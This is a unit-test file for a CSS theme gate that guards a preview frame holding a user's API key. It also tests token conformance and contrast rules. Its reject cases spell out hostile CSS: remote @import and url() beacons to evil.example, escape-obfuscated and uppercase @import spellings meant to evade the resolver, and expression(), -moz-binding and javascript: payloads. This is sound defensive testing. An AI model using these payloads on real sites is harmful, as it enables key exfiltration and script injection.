/**
 * Unit: lib/palette/gate.js — the deterministic gate for hand-edited theme CSS.
 *
 * This is the rung that stands between an author's typing and a SAME-ORIGIN,
 * un-sandboxed preview frame holding the user's BYOK OpenRouter key (HARD RULE
 * #24), so the tests are written the way a security boundary's tests have to be:
 * the reject cases are named ONE BY ONE rather than counted, because a gate that
 * quietly stops finding one of them still passes a test that only asserts "some
 * findings".
 *
 * THE CORPUS SWEEP IS THE OTHER HALF, and it is what makes the gate honest rather
 * than merely strict. `gateCss` — the component gate — rejects all 33 shipped
 * themes, so the cheap move (reuse it) would have produced a gate that was red on
 * every palette in the catalog before the author touched anything. Every shipped
 * theme passing, and the generated template passing on the FAIL-CLOSED default
 * registry, is the acceptance criterion.
 */

const { test, describe } = require('node:test');
const { themeEntries, themePath } = require('../../../lib/palette/files.js');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const { gateThemeCss, BASE_THEME, ENGINE_THEME_IMPORT_RE, ENGINE_DEFAULTED_TOKENS, CORE_CONTRAST_RULES } = require('../../../lib/palette/gate.js');
const { findCssImports } = require('../../../lib/core/css-scan.js');
const { THEME_NAME_IMPORT_RE } = require('../../../lib/engine/themes.js');
const { parseTheme, themeRecordView } = require('../../../lib/palette/parse.js');
const { deriveTheme, requiredTokenList, REQUIRED_TOKENS } = require('../../../lib/palette/derive.js');
const { serializeTheme } = require('../../../lib/palette/serialize.js');
const { STARTERS, getStarter } = require('../../../lib/palette/starters.js');

const ROOT = path.join(__dirname, '..', '..', '..');
const THEMES_DIR = path.join(ROOT, 'palettes');
const THEME_FILES = themeEntries(THEMES_DIR).filter(f => f.endsWith('.css')).sort();
const readTheme = f => fs.readFileSync(themePath(THEMES_DIR, f), 'utf8');
/** The live registry a Studio host would pass: every shipped palette + the base. */
const REGISTRY = [...THEME_FILES.map(f => f.replace(/\.css$/, '')), BASE_THEME];

const errors = r => r.findings.filter(f => f.level === 'error');
/**
 * The shipped themes whose COMMENTS spell `url(` or `@import`. The count check (lib/core/css-check.js) reads comments on
 * purpose and refuses them at 'untrusted', the level this gate runs: the decision note
 * (engineering/decisions/2026-12-02-segno-css-trust-levels.md) accepts that cost for hostile input, and shipped themes
 * are 'trusted'. Pinned by name, so the cost stays measured rather than growing quietly.
 */
const COUNTED_BY_COMMENT = ['a11y-achromatopsia.css', 'a11y-base.css', 'a11y-deuteranopia.css', 'a11y-protanopia.css', 'a11y-tritanopia.css', 'cuoio.css', 'indaco.css'];  // onyx left the list when its containment comment (which named `@import`) left with the Mermaid colors (#3562)
const beyondCount = r => errors(r).filter(f => f.check !== 'countBackstop');
const rules = r => errors(r).map(f => f.rule);

/**
 * A minimal self-contained theme: every contract token at `:root`, plus a header. Gray, except where the two contrast
 * rules (spec/PALETTE-1.0.md §4.3) need a pair to read: a white page, deep category solids under white, black ink on a
 * gray pale color or ramp step, a black text tier on the page, and a light "no data" fill each ramp's gray steps and
 * the page stand off. The diverging ramp's two ends are hues, at the gray's lightness, so the probe is an ordinary
 * two-hue theme and owes no diverging marks (§4.1); a gray ramp's cases build their own.
 */
const probeValue = (n) => (n === 'bg' || n === 'on-mark' || n === 'on-cat' ? '#FFFFFF'
  : n === 'seq-empty' || n === 'div-empty' ? '#D0D0D0'
  : n === 'div-1' ? '#5E87C7' : n === 'div-9' ? '#C26F5A'
  // Every solid is deep under the white ink, and stands off the white page (Rule 1): the categories, the neutral and the
  // status fills in both intensities.
  : /^cat-\d+$/.test(n) || n === 'cat-neutral' || /^(pass|warn|fail|info|mute)-mark(-vivid)?$/.test(n) ? '#1F3A93'
    // Every ink that is text reads on its ground (Rule 2), the status inks included, on both pages.
    : n === 'on-cat-pale' || /^on-(seq|div)-\d$/.test(n) || /^seq-text-\d$/.test(n) || /^(pass|warn|fail|info|mute)$/.test(n) ? '#000000' : '#808080');
function fullTheme(extra = '', overrides = {}) {
  const decls = requiredTokenList().map(n => `  --${n}: ${overrides[n] ?? probeValue(n)};`).join('\n');
  return `/* @theme probe */\n@import 'lattice';\n\n:root {\n${decls}\n}\n${extra}`;
}

describe('theme gate — the shipped corpus', () => {
  test('all 33 shipped themes pass every check but the comment count', () => {
    // 33, up from 32: carbone grew a curated light face and took the house two-file shape, so the corpus gained `carbone-dark`.
    assert.equal(THEME_FILES.length, 33, 'the corpus is 33 themes; update this test if that changes');
    const failed = [];
    for (const f of THEME_FILES) {
      const r = gateThemeCss(readTheme(f), { knownThemes: REGISTRY });
      if (beyondCount(r).length) failed.push([f, beyondCount(r).map(e => `${e.rule}: ${e.message}`)]);
    }
    assert.deepEqual(failed, [], 'a shipped theme must never be indicted by the theme gate for what it IS');
  });

  test('the count check flags exactly the shipped themes whose comments spell url( or @import', () => {
    const counted = THEME_FILES.filter(f => errors(gateThemeCss(readTheme(f), { knownThemes: REGISTRY })).some(e => e.check === 'countBackstop'));
    assert.deepEqual(counted, COUNTED_BY_COMMENT);
    // Each one for a comment alone: with its comments removed, the theme passes.
    const { stripCssComments } = require('../../../lib/core/css-comments.js');
    for (const f of counted) assert.deepEqual(rules(gateThemeCss(stripCssComments(readTheme(f)), { knownThemes: REGISTRY })), [], f);
  });

  test('no shipped theme is BLOCKED out of the preview frame, except by the comment count', () => {
    const blocked = THEME_FILES.filter(f => gateThemeCss(readTheme(f), { knownThemes: REGISTRY }).findings.some(x => x.blocking && x.check !== 'countBackstop'));
    assert.deepEqual(blocked, []);
  });

  test('the 14 `*-dark` wrappers and the 5 a11y variants read as COMPOSING; the 14 palettes do not', () => {
    const composing = THEME_FILES.filter(f => gateThemeCss(readTheme(f), { knownThemes: REGISTRY }).composes);
    // 19, up from 18: carbone grew a curated light face and took the house two-file shape, so the corpus gained `carbone-dark`, which composes like every other wrapper.
    assert.equal(composing.length, 19, '14 *-dark wrappers + a11y-base + its 4 variants');
    assert.ok(composing.includes('ardesia-dark.css'));
    assert.ok(composing.includes('a11y-deuteranopia.css'));
    assert.ok(!composing.includes('ardesia.css'), "importing only 'lattice' is not composition — the base supplies no palette tokens");
  });

  test('a composing theme is never indicted for the tokens it INHERITS', () => {
    // palettes/ardesia-dark/ardesia-dark.css is, in its entirety, `@import 'ardesia';` plus a
    // `color-scheme: dark` root block. It declares 0 of the 107 contract tokens and
    // is completely correct; a conformance rung that ran over it would report ~107
    // phantom errors against a shipped file.
    const r = gateThemeCss(readTheme('ardesia-dark.css'), { knownThemes: REGISTRY });
    assert.equal(themeRecordView(parseTheme(readTheme('ardesia-dark.css'))).tokens.length, 0);
    assert.deepEqual(rules(r), []);
    assert.deepEqual(r.findings.filter(f => f.rule === 'token-missing'), []);
  });

  test('exactly 3 shipped themes carry non-root rules, and they warn rather than fail', () => {
    const withTail = THEME_FILES.filter(f => gateThemeCss(readTheme(f), { knownThemes: REGISTRY }).findings.some(x => x.rule === 'non-root-rule'));
    assert.deepEqual(withTail, ['a11y-base.css', 'concrete.css', 'onyx.css']);
    for (const f of withTail) assert.deepEqual(beyondCount(gateThemeCss(readTheme(f), { knownThemes: REGISTRY })), []);
  });
});

describe('theme gate — the generated template', () => {
  test("serializeTheme's own output passes on the FAIL-CLOSED default registry", () => {
    // No `knownThemes` argument at all. The design note's blocking rung tripped on
    // the template itself (`findCssExfil` bans `@import` outright, and the template
    // opens with `@import 'lattice'`), which is the defect this allowlist exists to
    // fix — so the template passing with nothing passed in is the acceptance case.
    for (const s of STARTERS) {
      const css = serializeTheme(deriveTheme(s.essentials), { name: s.name, label: s.label });
      const r = gateThemeCss(css);
      assert.deepEqual(errors(r), [], `${s.name} template must gate clean`);
      assert.equal(r.blocked, false);
      assert.equal(r.composes, false);
    }
  });

  test('a description carrying a hostile import is neutralized by the header comment, and the count check still names it', () => {
    // `serializeTheme` puts the free-text description in a `/* … */` header, and the
    // gate masks comments before scanning — so no import or fetch is read from it. The
    // count check reads comments on purpose (lib/core/css-check.js), so it refuses the
    // sheet anyway: a fail-safe, and the only finding.
    const s = getStarter('dusk');
    const css = serializeTheme(deriveTheme(s.essentials), {
      name: 'dusk', label: 'Dusk', description: "like @import url(https://evil.example/x.css); but warmer",
    });
    assert.deepEqual(errors(gateThemeCss(css)).map(f => f.check), ['countBackstop']);
  });

  test('a fetch is reported before a rejected import, as before the trust levels (the first finding is the message an import shows)', () => {
    const r = gateThemeCss("@import 'nope';\na { b: url(//evil.example/x) }");
    assert.deepEqual(errors(r).map(f => f.rule), ['css-url-remote', 'theme-import']);
  });
});

describe('theme gate — the @import allowlist, reject case by reject case', () => {
  const gate = (imp, opts) => gateThemeCss(fullTheme().replace("@import 'lattice';", imp), opts);
  // Asserts on the theme-import rung specifically: a `url()` target also trips
  // `css-url-remote` (the component gate's own remote-fetch scan, which this gate
  // keeps), and a target that leaves the CSS unparseable — an unterminated string —
  // costs the conformance rung its root block. Both are correct; neither is what
  // these cases are pinning.
  const rejects = (imp, why, opts = { knownThemes: REGISTRY }) => {
    const r = gate(imp, opts);
    assert.equal(r.findings.filter(f => f.rule === 'theme-import').length, 1,
      `${why}: expected exactly one theme-import error for ${imp}, got ${JSON.stringify(rules(r))}`);
    assert.equal(r.ok, false, `${why}: ${imp} must not pass`);
    assert.equal(r.blocked, true, `${why}: a rejected import must pause the CSS out of the frame`);
  };

  test('@import url(…) — the remote fetch', () => {
    rejects('@import url(https://evil.example/x.css);', 'bare url()');
    rejects("@import url('//evil.example/x.css');", 'protocol-relative url()');
    rejects('@import url("data:text/css,a{}");', 'even a data: url() — a theme imports THEMES, nothing else');
  });

  test('a quoted target that is not a bare theme name', () => {
    rejects("@import 'https://evil.example/x.css';", 'quoted absolute URL');
    rejects("@import './sibling.css';", 'quoted relative path');
    rejects("@import 'palettes/ardesia/ardesia.css';", 'quoted path that contains a real theme name');
    rejects("@import '';", 'empty target');
  });

  test('an UNREGISTERED bare name — the hoisted relative fetch', () => {
    // ThemeStore.resolveThemeImports leaves an unknown name in place and
    // composeCss's hoistImports lifts it to the top of the sheet, where CSS
    // resolves it as a relative URL. This is the case a naive "drop the @import
    // rule for themes" relaxation would have admitted.
    rejects("@import 'not-a-registered-theme';", 'unknown name');
    rejects("@import 'ardesia';", 'known to the catalog but not to THIS registry', { knownThemes: ['lattice'] });
  });

  test('a qualifier tail — it stops the import resolving against the registry', () => {
    rejects("@import 'ardesia' screen;", 'media query');
    rejects("@import 'ardesia' layer(palette);", 'layer()');
    rejects("@import 'ardesia' supports(display: grid);", 'supports()');
  });

  test('an unquoted or unterminated target', () => {
    rejects('@import ardesia;', 'unquoted');
    rejects("@import 'ardesia;", 'unterminated string — fail closed, never certify what nobody can read');
  });

  test('an escape-obfuscated import cannot dodge the scan', () => {
    rejects('@imp\\ort url(https://evil.example/x.css);', 'CSS escape in the at-keyword');
  });

  /**
   * THE DECODE-STEP DRIFT. The gate DETECTS with browser semantics (escapes decoded,
   * at-keyword case-insensitive) and must JUDGE with the engine resolver's (raw bytes,
   * case-sensitive). The first cut conflated them: it tested a re-derived name grammar
   * against the DECODED target, so both of these read as the registered theme `ardesia`
   * and passed with `ok:true, blocked:false` — while the engine left the import in
   * place for `hoistImports` to lift into position 0 of the composed sheet.
   */
  test('an ESCAPED spelling of a registered name is rejected, not decoded into a pass', () => {
    rejects("@import '\\61 rdesia';", 'hex escape spelling `ardesia`');
    rejects("@import '\\000061rdesia';", '6-digit hex escape');
    rejects("@import 'arde\\sia';", 'identity escape mid-name');
  });

  test('an UPPERCASE at-keyword is rejected — the resolver is case-sensitive, browsers are not', () => {
    rejects("@IMPORT 'ardesia';", 'uppercase @IMPORT');
    rejects("@Import 'ardesia';", 'mixed case');
  });

  test('a SELF-import is rejected — the engine breaks the cycle by leaving it in the sheet', () => {
    // `resolveThemeImports` leaves a cycle-broken import in place and `hoistImports`
    // lifts it, so a perfectly registered name reaches position 0 as a live fetch.
    // The sheet's own identity comes from its `@theme` directive, as ThemeStore reads it.
    const css = fullTheme().replace("@import 'lattice';", "@import 'probe';\n@import 'lattice';");
    const r = gateThemeCss(css, { knownThemes: [...REGISTRY, 'probe'] });
    const imp = r.findings.filter((f) => f.rule === 'theme-import');
    assert.equal(imp.length, 1);
    assert.match(imp[0].message, /cannot import itself/);
    assert.equal(r.blocked, true);
  });

  test('`knownThemes` accepts a PREDICATE, so a host can answer more than set membership', () => {
    const css = fullTheme().replace("@import 'lattice';", "@import 'ardesia';");
    assert.equal(gateThemeCss(css, { knownThemes: () => true }).blocked, false);
    assert.equal(gateThemeCss(css, { knownThemes: () => false }).blocked, true);
  });

  test('ALLOWED: a bare quoted import of a registered theme name', () => {
    for (const imp of ["@import 'lattice';", '@import "ardesia";', "@import 'a11y-base';", '@import"ardesia";']) {
      const r = gate(imp, { knownThemes: REGISTRY });
      assert.deepEqual(rules(r), [], `${imp} must be allowed`);
      assert.equal(r.blocked, false);
    }
  });

  test('an @import inside a COMMENT is not an import, and only the count check names it', () => {
    // The comment is masked, so no import or fetch is read from it. The count check reads comments on purpose
    // (lib/core/css-check.js), so it is the one finding.
    const r = gateThemeCss(fullTheme('/* see @import url(https://example.com/x.css) for why not */'), { knownThemes: REGISTRY });
    assert.deepEqual(rules(r), ['css-count']);
  });

  test('an @import spelled inside a STRING VALUE is rejected anyway — fail closed', () => {
    // Known and deliberate: the scanner strips comments, not string literals (the
    // same limitation `lib/layout/gate.js` records for its own scanners — blanking
    // strings would blind the url() target reads). A decorative
    // `content: "@import url(x)"` is therefore reported. No shipped theme hits it,
    // and the failure direction is the safe one.
    const r = gateThemeCss(fullTheme('.probe::after { content: "@import url(x)"; }'), { knownThemes: REGISTRY });
    assert.ok(rules(r).includes('theme-import'));
  });
});

describe('theme gate — the safety rung the component gate contributes', () => {
  const gate = extra => gateThemeCss(fullTheme(extra), { knownThemes: REGISTRY });

  test('a remote url() beacon is blocked', () => {
    const r = gate(':root { --x: url(https://evil.example/?leak); }');
    assert.deepEqual(rules(r), ['css-url-remote']);
    assert.equal(r.blocked, true);
  });

  test('expression(), -moz-binding and javascript: are blocked', () => {
    assert.deepEqual(rules(gate('.p { width: expression(alert(1)); }')), ['css-expression']);
    assert.deepEqual(rules(gate('.p { -moz-binding: url(#x); }')), ['css-binding']);
    assert.deepEqual(rules(gate('.p { background: javascript:alert(1); }')), ['css-scheme']);
  });

  test('an on-device url() — a #fragment ref or an inline data: URI — is allowed', () => {
    assert.deepEqual(rules(gate('.p { filter: url(#blur); background-image: url(data:image/svg+xml,%3Csvg/%3E); }')), []);
  });

  test('an empty stylesheet is an error, not a pass', () => {
    assert.equal(gateThemeCss('   ').ok, false);
    assert.deepEqual(gateThemeCss('').findings.map(f => f.rule), ['empty-css']);
  });
});

describe('theme gate — conformance against the contract', () => {
  test('a self-contained theme missing a no-safe-default token is an ERROR that names it', () => {
    const css = fullTheme().replace(/^ {2}--spectrum: [^\n]*\n/m, '');
    const r = gateThemeCss(css, { knownThemes: REGISTRY });
    const missing = r.findings.filter(f => f.rule === 'token-missing');
    assert.equal(missing.length, 1);
    assert.match(missing[0].message, /--spectrum/);
    assert.equal(r.ok, false);
  });

  test('a conformance error does NOT block the preview — only the safety rung does', () => {
    // A theme missing a token is wrong and still renders; pausing it out of the
    // frame would hide the very thing the author is trying to fix.
    const r = gateThemeCss(fullTheme().replace(/^ {2}--spectrum: [^\n]*\n/m, ''), { knownThemes: REGISTRY });
    assert.equal(r.ok, false);
    assert.equal(r.blocked, false);
  });

  test('a token declared under `:root:root` or `:where(:root)` still counts as declared', () => {
    const css = fullTheme().replace(/^ {2}--spectrum: ([^\n]*)\n/m, '') + '\n:root:root { --spectrum: linear-gradient(90deg, #000, #fff); }\n';
    assert.deepEqual(gateThemeCss(css, { knownThemes: REGISTRY }).findings.filter(f => f.rule === 'token-missing'), []);
  });

  test('`color-scheme` under a root selector is not mistaken for a token', () => {
    const r = gateThemeCss(fullTheme() + '\n:root { color-scheme: dark; }\n', { knownThemes: REGISTRY });
    assert.deepEqual(rules(r), []);
    assert.deepEqual(r.findings.filter(f => f.rule === 'non-root-rule'), []);
  });
});

describe('theme gate — the pinned constants', () => {
  test('ENGINE_DEFAULTED_TOKENS is exactly the contract set no self-contained palette declares', () => {
    // Re-derived from the corpus rather than asserted, so the allowlist fails on a
    // STALE entry (a token a palette started declaring) as well as on a missing one.
    const required = requiredTokenList();
    const undeclared = new Set(required);
    let selfContained = 0;
    for (const f of THEME_FILES) {
      const view = themeRecordView(parseTheme(readTheme(f)));
      const composes = view.atRules.some(a => a.name === 'import' && !/^(['"])lattice\1$/.test(a.prelude.replace(/;$/, '').trim()));
      if (composes) continue;
      selfContained++;
      for (const t of view.tokens) undeclared.delete(t.name);
    }
    assert.equal(selfContained, 14, 'the 14 palettes whose only import is the base');
    assert.deepEqual([...undeclared].sort(), Object.keys(ENGINE_DEFAULTED_TOKENS).sort());
  });

  test('every ENGINE_DEFAULTED_TOKENS name really is defaulted at :root in the engine', () => {
    const base = fs.readFileSync(path.join(ROOT, 'lib', 'base', 'base.tokens.css'), 'utf8');
    for (const name of Object.keys(ENGINE_DEFAULTED_TOKENS)) {
      assert.match(base, new RegExp(`--${name}:\\s*var\\(`), `--${name} must have an engine default, or it is not a warning`);
    }
  });

  test('BASE_THEME agrees with the engine resolver it mirrors', () => {
    const src = fs.readFileSync(path.join(ROOT, 'lib', 'engine', 'themes.js'), 'utf8');
    assert.match(src, new RegExp(`const BASE_THEME = '${BASE_THEME}'`));
  });

  /**
   * THE INVARIANT, EXECUTED RATHER THAN COMPARED.
   *
   * The first version of this pin read `THEME_NAME_IMPORT_RE`'s character class out of
   * the engine source and compared it to a re-derived name regex — which is a claim
   * about two strings, not about behavior. It passed while the gate was admitting
   * `@import '\61 rdesia'`, because the drift was in the DECODE STEP, which a
   * character-class comparison cannot model.
   *
   * What has to be true is a SUBSET relation over statements: everything this gate
   * allows, the engine's resolver consumes, capturing the same name. So run the
   * engine's own regex — lifted from its source, not retyped — over every allowed
   * statement, and over a corpus that includes the spellings that broke it.
   */
  test('every statement the gate ALLOWS is one the engine resolver consumes, same name', () => {
    // THE ENGINE'S OWN REGEX OBJECT, imported rather than re-typed or scraped. It is
    // `/g`, so `lastIndex` is reset before each `exec` — a shared stateful regex that
    // silently skips a match would make this pin pass for the wrong reason.
    const engineRe = THEME_NAME_IMPORT_RE;

    const statements = [
      "@import 'lattice';", '@import "ardesia";', '@import"ardesia";', "@import\t'ardesia' ;",
      "@import '\\61 rdesia';", "@IMPORT 'ardesia';", '@import url(https://e/x.css);',
      "@import 'ardesia' screen;", '@import ardesia;', "@import './a.css';", "@import 'probe';",
    ];
    let allowed = 0;
    for (const stmt of statements) {
      const css = fullTheme().replace("@import 'lattice';", stmt);
      const r = gateThemeCss(css, { knownThemes: [...REGISTRY, 'probe'] });
      const imp = findCssImports(css)[0];
      if (r.findings.some((f) => f.rule === 'theme-import')) continue;
      allowed++;
      engineRe.lastIndex = 0;
      const m = engineRe.exec(imp.raw + ';');
      assert.ok(m, `the engine resolver must consume an allowed statement: ${stmt}`);
      assert.equal(m[0].length, imp.raw.length + 1, `${stmt}: the resolver must consume the WHOLE statement, not a prefix`);
      assert.ok(ENGINE_THEME_IMPORT_RE.test(imp.raw), stmt);
      assert.equal(ENGINE_THEME_IMPORT_RE.exec(imp.raw)[2], m[2], `${stmt}: gate and resolver must read the same name`);
    }
    assert.equal(allowed, 4, 'the four well-formed spellings, and only those');
  });
});

/**
 * spec/PALETTE-1.0.md §4.3, pair by pair. The pairs are written here from REQUIRED_TOKENS (every category solid, pale
 * color and ramp step the contract requires), not read back from CORE_CONTRAST_RULES, so a rule list that drops a slot
 * or a ramp fails: the dropped pair's break goes uncaught.
 */
describe('theme gate — the contrast rules, pair by pair', () => {
  const pairs = [
    ...REQUIRED_TOKENS.chart.filter((n) => /^cat-\d+$/.test(n)).flatMap((n) => [[n, 'bg'], ['on-cat', n]]),
    ...REQUIRED_TOKENS.semantic.filter((n) => /^(pass|warn|fail|info|mute)-mark$/.test(n)).map((n) => ['on-mark', n]),
    // Every status solid in both intensities, and the neutral, stands off the page under its ink (Rule 1).
    ...REQUIRED_TOKENS.semantic.filter((n) => /^(pass|warn|fail|info|mute)-mark$/.test(n)).map((n) => [n, 'bg']),
    ...REQUIRED_TOKENS.semantic.filter((n) => /^(pass|warn|fail|info)-mark-vivid$/.test(n)).flatMap((n) => [[n, 'bg'], ['on-mark', n]]),
    ...REQUIRED_TOKENS.chart.filter((n) => n === 'cat-neutral').flatMap((n) => [[n, 'bg'], ['on-cat', n]]),
    // A status ink is text on both pages (Rule 2).
    ...REQUIRED_TOKENS.semantic.filter((n) => /^(pass|warn|fail|info|mute)$/.test(n)).flatMap((n) => [[n, 'bg'], [n, 'bg-alt']]),
    ...REQUIRED_TOKENS.categorical.filter((n) => /^cat-\d+-pale$/.test(n)).map((n) => ['on-cat-pale', n]),
    ...REQUIRED_TOKENS.ramps.filter((n) => /^(seq|div)-\d$/.test(n)).map((n) => [`on-${n}`, n]),
    ...REQUIRED_TOKENS.ramps.filter((n) => /^seq-text-\d$/.test(n)).map((n) => [n, 'bg']),
    // Rule 3: every step off its ramp's "no data" fill, and the diverging one off the page.
    ...REQUIRED_TOKENS.ramps.filter((n) => /^(seq|div)-\d$/.test(n)).map((n) => [n, `${n.split('-')[0]}-empty`]),
    ...REQUIRED_TOKENS.ramps.filter((n) => n === 'div-empty').map((n) => [n, 'bg']),
  ];
  const key = ([ink, ground]) => `${ink} on ${ground}`;
  const contrast = (r) => r.findings.filter((f) => f.rule.startsWith('contrast'));

  test('the rules check exactly the 12 solids, the 9 status solids, the neutral, 5 status inks, 12 pale colors, 18 ramp steps, 4 text tiers and the 19 "no data" pairs the contract requires', () => {
    // 24 category pairs, 5 inks on the status solids, 5 status solids off the page, 8 for the 4 vivid solids, 2 for
    // the neutral, 10 status inks on two pages, 12 pale colors, 18 ramp steps, 4 text tiers, 19 "no data" pairs.
    assert.equal(pairs.length, 24 + 5 + 5 + 8 + 2 + 10 + 12 + 18 + 4 + 18 + 1);
    assert.deepEqual(CORE_CONTRAST_RULES.filter((r) => !r.optional).map((r) => key([r.ink, r.ground])).sort(), pairs.map(key).sort());
  });

  test('the only optional pairs are the eight diverging marks on their steps, measured where a theme names one', () => {
    const marks = [1, 2, 3, 4, 6, 7, 8, 9].map((n) => [`div-${n}-mark`, `div-${n}`]);
    assert.deepEqual(CORE_CONTRAST_RULES.filter((r) => r.optional).map((r) => key([r.ink, r.ground])).sort(), marks.map(key).sort());
  });

  test('the probe theme meets every rule', () => {
    assert.deepEqual(contrast(gateThemeCss(fullTheme())).map((f) => f.message), []);
  });

  for (const [ink, ground] of pairs) {
    test(`${ink} on ${ground} at 1:1 is caught`, () => {
      const r = gateThemeCss(fullTheme('', { [ground]: probeValue(ink) }));
      assert.ok(contrast(r).some((f) => f.level === 'error' && f.message.startsWith(`--${ink} on --${ground} is 1.00:1`)),
        `${key([ink, ground])} broke unseen: ${contrast(r).map((f) => f.message).join(' | ')}`);
    });
  }
});

describe('theme gate — a missing 1.0 token says why it is required', () => {
  test('a 1.0 addition is required so the theme owns the job; an older token is required because nothing else paints it', () => {
    const drop = (css, name) => css.split('\n').filter((l) => !l.startsWith(`  --${name}:`)).join('\n');
    const r = gateThemeCss(drop(drop(fullTheme(), 'cat-9'), 'accent'));
    const msg = (n) => r.findings.find((f) => f.rule === 'token-missing' && f.message.startsWith(`--${n} `))?.message ?? '';
    assert.match(msg('cat-9'), /THEME 1\.0 requires it so the theme owns the job/);
    assert.doesNotMatch(msg('cat-9'), /invalid value/);
    assert.match(msg('accent'), /gives it no default/);
  });
});

describe('theme gate — a core color outside the root body is an error, wherever it hides', () => {
  const shapes = {
    'a rule nested in :root': ':root { & { --cat-1: #ffffff; } }',
    'a non-root :root selector': ':root:not(.zz) { --cat-1: #ffffff; }',
    body: 'body { --cat-1: #ffffff; }',
    html: 'html { --cat-1: #ffffff; }',
    'the universal selector': '* { --cat-1: #ffffff; }',
    section: 'section { --cat-1: #ffffff; }',
    'a bare declaration in @scope': '@scope (.x) { --cat-1: #ffffff; }',
    '@media': '@media all { :root { --cat-1: #ffffff; } }',
    '@supports': '@supports (color: red) { :root { --cat-1: #ffffff; } }',
    '@layer': '@layer l { :root { --cat-1: #ffffff; } }',
  };
  for (const [where, extra] of Object.entries(shapes)) {
    test(where, () => {
      const r = gateThemeCss(fullTheme(extra));
      assert.ok(r.findings.some((f) => f.level === 'error' && ['contrast-scoped', 'contrast-conditional'].includes(f.rule) && f.message.startsWith('--cat-1 ')),
        r.findings.map((f) => f.rule).join(', '));
      assert.equal(r.ok, false);
    });
  }
});

describe('theme gate — a composing theme is measured against what it inherits', () => {
  const parent = fullTheme().replace('/* @theme probe */', '/* @theme parent */');
  const child = "/* @theme kid */\n@import 'parent';\n:root { --on-cat: #1F3A93; }";
  test('with the parent in reach, an --on-cat override that matches the solids fails Rule 1', () => {
    const r = gateThemeCss(child, { knownThemes: [BASE_THEME, 'parent'], parentCss: (n) => (n === 'parent' ? parent : null) });
    assert.ok(r.findings.some((f) => f.rule === 'contrast-strong'));
  });
  test('with the parent in reach, an --on-mark override that matches the status solids fails Rule 1 too', () => {
    const kid = "/* @theme kid */\n@import 'parent';\n:root { --on-mark: #1F3A93; }";
    const r = gateThemeCss(kid, { knownThemes: [BASE_THEME, 'parent'], parentCss: (n) => (n === 'parent' ? parent : null) });
    assert.ok(r.findings.some((f) => f.rule === 'contrast-strong' && /on-mark/.test(f.message)), JSON.stringify(r.findings));
  });
  test('with the parent out of reach, the half-declared pairs are unmeasured, never passed', () => {
    const r = gateThemeCss(child, { knownThemes: [BASE_THEME, 'parent'] });
    assert.deepEqual([...new Set(r.findings.map((f) => f.rule))], ['contrast-unmeasured']);
  });
});

describe('theme gate — the diverging marks (spec/PALETTE-1.0.md §4.1, §4.3 Rule 2)', () => {
  // The probe's ramp steps are #808080; a mark ink is measured only where the theme names one.
  const marks = (ink) => [1, 2, 3, 4, 6, 7, 8, 9].map((n) => `  --div-${n}-mark: ${ink};`).join('\n');
  // A gray diverging ramp: both ends the probe's gray.
  const gray = (extra = '') => fullTheme('', { 'div-1': '#808080', 'div-9': '#808080' }).replace(/\n}\n$/, `\n${extra}\n}\n`);
  const themed = (ink) => gray(marks(ink));
  const markFindings = (r) => r.findings.filter((f) => /--div-\d-mark/.test(f.message));

  test('a theme with two hues and no marks is not asked for them', () => {
    assert.deepEqual(markFindings(gateThemeCss(fullTheme())), []);
    assert.deepEqual(gateThemeCss(fullTheme()).findings.filter((f) => f.rule === 'missing-mark'), []);
  });

  test('failing arm: a gray ramp that names no mark ink is an error (§4.1 MUST)', () => {
    const r = gateThemeCss(gray());
    assert.ok(r.findings.some((f) => f.rule === 'missing-mark' && f.level === 'error'), JSON.stringify(r.findings.map((f) => f.rule)));
    assert.deepEqual(gateThemeCss(themed('#3A3A3A')).findings.filter((f) => f.rule === 'missing-mark'), []);
  });

  test('failing arm: a gray ramp missing ONE step\'s ink is an error naming it', () => {
    const one = gray([1, 2, 4, 6, 7, 8, 9].map((n) => `  --div-${n}-mark: #3A3A3A;`).join('\n'));
    const f = gateThemeCss(one).findings.filter((x) => x.rule === 'missing-mark');
    assert.equal(f.length, 1);
    assert.match(f[0].message, /missing: --div-3-mark\)/);
  });

  test('failing arm: a one-hue ramp (a sepia monochrome) owes its marks like a gray one', () => {
    const sepia = fullTheme('', { 'div-1': '#9A7B4F', 'div-9': '#9A7B4F' });
    assert.ok(gateThemeCss(sepia).findings.some((x) => x.rule === 'missing-mark'));
  });

  test('a mark at 2:1 or more on its step passes', () => {
    assert.deepEqual(markFindings(gateThemeCss(themed('#3A3A3A'))), []);
  });

  test('failing arm: a mark under 2:1 on its step is an error, for each step that names it', () => {
    const bad = markFindings(gateThemeCss(themed('#707070')));
    assert.equal(bad.length, 8 * 2, 'eight steps, both faces');
    assert.ok(bad.every((f) => f.level === 'error' && /a diverging mark must show on its step/.test(f.message)), JSON.stringify(bad[0]));
  });
});
